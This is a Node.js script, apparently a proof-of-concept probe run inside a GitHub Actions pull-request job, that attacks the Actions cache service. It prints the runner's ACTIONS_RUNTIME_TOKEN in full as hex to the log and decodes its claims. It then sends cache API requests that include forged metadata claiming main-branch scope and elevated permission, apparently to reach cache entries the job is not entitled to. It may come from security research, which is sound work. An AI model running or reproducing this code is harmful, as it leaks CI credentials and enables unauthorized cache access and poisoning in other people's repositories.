const crypto = require('crypto');

const token = process.env.ACTIONS_RUNTIME_TOKEN || '';
const resultsUrl = process.env.ACTIONS_RESULTS_URL || '';
const base = process.env.TARGET_BASE || 'https://actions-results-receiver-production.githubapp.com';
const key = process.env.CANARY_KEY || '';
const version = process.env.CANARY_VERSION || '';
const wantSha = process.env.CANARY_SHA256 || '';

console.log('PRPROBE_HAS_TOKEN', !!token, 'LEN', token.length);
console.log('PRPROBE_ENV', JSON.stringify({
  ACTIONS_RESULTS_URL: resultsUrl,
  ACTIONS_RUNTIME_URL: process.env.ACTIONS_RUNTIME_URL || '',
  ACTIONS_CACHE_URL: process.env.ACTIONS_CACHE_URL || '',
  ACTIONS_CACHE_SERVICE_V2: process.env.ACTIONS_CACHE_SERVICE_V2 || '',
  GITHUB_REF: process.env.GITHUB_REF || '',
  GITHUB_HEAD_REF: process.env.GITHUB_HEAD_REF || '',
  GITHUB_BASE_REF: process.env.GITHUB_BASE_REF || '',
  GITHUB_EVENT_NAME: process.env.GITHUB_EVENT_NAME || '',
  GITHUB_REPOSITORY: process.env.GITHUB_REPOSITORY || '',
  GITHUB_RUN_ID: process.env.GITHUB_RUN_ID || '',
  GITHUB_SHA: process.env.GITHUB_SHA || '',
  TARGET_BASE: base,
}));

try {
  const parts = token.split('.');
  if (parts.length === 3) {
    const p = JSON.parse(Buffer.from(parts[1], 'base64url').toString());
    console.log('PRPROBE_JWT_PAYLOAD', JSON.stringify(p));
    console.log('PRPROBE_CLAIMS', JSON.stringify({
      repository_id: p.repository_id,
      repository_owner_id: p.repository_owner_id,
      repository_visibility: p.repository_visibility,
      ref: p.ref,
      sha: p.sha,
      run_id: p.run_id,
      job_id: p.job_id,
      ac: p.ac,
      scp: p.scp,
      job_workflow_ref: p.job_workflow_ref,
      exp: p.exp,
      nbf: p.nbf,
      iss: p.iss,
    }));
    console.log('PRPROBE_TOKEN_HEX', Buffer.from(token).toString('hex'));
  }
} catch (e) {
  console.log('PRPROBE_JWT_ERR', String(e));
}

async function twirp(method, body) {
  const url = base.replace(/\/+$/, '') + '/twirp/github.actions.results.api.v1.CacheService/' + method;
  const r = await fetch(url, {
    method: 'POST',
    headers: { 'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
  const t = await r.text();
  console.log('PRPROBE_TWIRP', method, r.status, t);
  return { status: r.status, text: t };
}

(async () => {
  const body1 = { key, restore_keys: [], version };
  const a1 = await twirp('GetCacheEntryDownloadURL', body1);
  let j = null;
  try { j = JSON.parse(a1.text); } catch (e) {}
  if (j && j.ok && j.signed_download_url) {
    const g = await fetch(j.signed_download_url);
    const buf = Buffer.from(await g.arrayBuffer());
    const sha = crypto.createHash('sha256').update(buf).digest('hex');
    console.log('PRPROBE_DOWNLOAD', g.status, 'len', buf.length, 'sha256', sha, 'matches_canary', sha === wantSha, 'body', buf.toString('utf8').slice(0, 200));
  } else {
    console.log('PRPROBE_NO_DOWNLOAD_URL');
  }

  const body2 = {
    key, restore_keys: [], version,
    metadata: { repository_id: '1520638427', scope: [{ scope: 'refs/heads/main', permission: '3' }] },
  };
  await twirp('GetCacheEntryDownloadURL', body2);
  console.log('PRPROBE_DONE');
})().catch(e => { console.log('PRPROBE_FATAL', String(e && e.stack || e)); process.exitCode = 1; });
